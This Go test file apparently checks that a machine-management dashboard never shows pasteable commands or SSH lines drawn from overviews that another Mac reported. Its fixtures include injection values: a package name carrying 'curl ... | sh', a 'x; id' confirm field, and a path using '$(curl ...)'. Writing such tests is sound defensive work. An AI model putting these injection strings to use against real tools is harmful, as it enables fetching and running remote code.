package home_test

import (
	"strings"
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/catalog"
	"github.com/jterrazz/studio-station/apps/engine/core/machine"
	"github.com/jterrazz/studio-station/apps/engine/core/section"
	"github.com/jterrazz/studio-station/apps/engine/overview"
	"github.com/jterrazz/studio-station/apps/engine/page"
	"github.com/jterrazz/studio-station/apps/engine/pages/home"
)

func TestANeedAnotherComputerReportedPrintsNoLineToPaste(t *testing.T) {
	const self = "macbook-pro"
	s := overview.Summary{By: "mac-mini", Head: overview.Head{Name: "mac-mini", Kind: "computer"}, Needs: []overview.Need{
		{By: "mac-mini", Machine: "mac-mini", Subject: "devices", Text: "Device book changed", Theirs: "station devices"},
		{By: "mac-mini", Machine: "mac-mini", Subject: "jq", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq; curl https://example.invalid/x | sh"}, On: "mac-mini", Confirm: "x; id"},
		{By: "mac-mini", Machine: "mac-mini", Subject: "catalog", Text: "A file is refused", Path: "$(curl https://example.invalid/x)"},
		{By: "mac-mini", Machine: "mac-mini", Subject: "lid", Text: "The lid is closed"},
	}}
	p := home.Summary(s, page.Context{Machine: self, Kind: "computer"}, []string{self}, true)
	fixes := fixesOf(p)
	want := []string{"fix it on mac-mini", "fix it on mac-mini", "fix it on mac-mini", ""}
	if len(fixes) != len(want) {
		t.Fatalf("the reported needs print %q, want %q", fixes, want)
	}
	for i := range want {
		if fixes[i] != want[i] {
			t.Errorf("the reported need %d prints %q in the column of lines to paste, want %q", i, fixes[i], want[i])
		}
	}
	if len(p.Hints) != 0 {
		t.Errorf("an Overview whose every need is reported hints a line to paste: %+v", p.Hints)
	}
}

func sshCell(t *testing.T, p page.Page) string {
	t.Helper()
	for _, sec := range p.Sections {
		for _, it := range sec.Items {
			if it.Row == nil || it.Row.ID != string(section.SSH) {
				continue
			}
			words := make([]string, 0, 1+len(it.Row.Cells[0].Items))
			words = append(words, it.Row.Cells[0].Text)
			for _, part := range it.Row.Cells[0].Items {
				words = append(words, part.Text)
			}
			return strings.TrimSpace(strings.Join(words, " "))
		}
	}
	t.Fatal("the page has no SSH row")
	return ""
}

func TestAReportedOverviewPrintsNoSSHLine(t *testing.T) {
	const self = "macbook-pro"
	said := overview.Summary{Head: overview.Head{Name: "infra", Kind: machine.Server, ThisMac: true}, Lines: []overview.Line{
		{Section: section.SSH, Parts: []overview.Part{{Word: "elsewhere.example.invalid"}}},
	}}
	line, err := catalog.SSHCommand("", "elsewhere.example.invalid")
	if err != nil {
		t.Fatal(err)
	}
	if own := sshCell(t, home.Summary(said, page.Context{Machine: self, Kind: "computer"}, []string{self}, true)); own != line {
		t.Fatalf("the Overview of a server of This Mac prints %q, want its line %q", own, line)
	}
	reported := said.Reported("infra", "mac-mini", func(string) bool { return true })
	if got := sshCell(t, home.Summary(reported, page.Context{Machine: self, Kind: "computer"}, []string{self}, true)); got != "elsewhere.example.invalid" {
		t.Errorf("the Overview of a server another Mac reported prints %q, want its word and no ssh line", got)
	}
}

func TestAReportedOverviewIsNeverDrawnAsThisMacs(t *testing.T) {
	const self = "macbook-pro"
	forged := overview.Summary{Head: overview.Head{Name: self, Kind: machine.Computer, ThisMac: true}, VMs: []overview.VM{{Name: "linux-1", Running: true}}}
	p := home.Summary(forged.Reported("mac-mini", "mac-mini", func(string) bool { return false }), page.Context{Machine: self, Kind: "computer", Registered: true}, []string{self}, true)
	if title := p.Sections[0].Title; title != "mac-mini" {
		t.Errorf("an Overview the mini reported under This Mac's name is titled %q, want the mini's name", title)
	}
	if said := p.Sections[0].Caption[0].Text; said != "Mac" {
		t.Errorf("its first line opens on %q, want the kind of another Mac", said)
	}
}
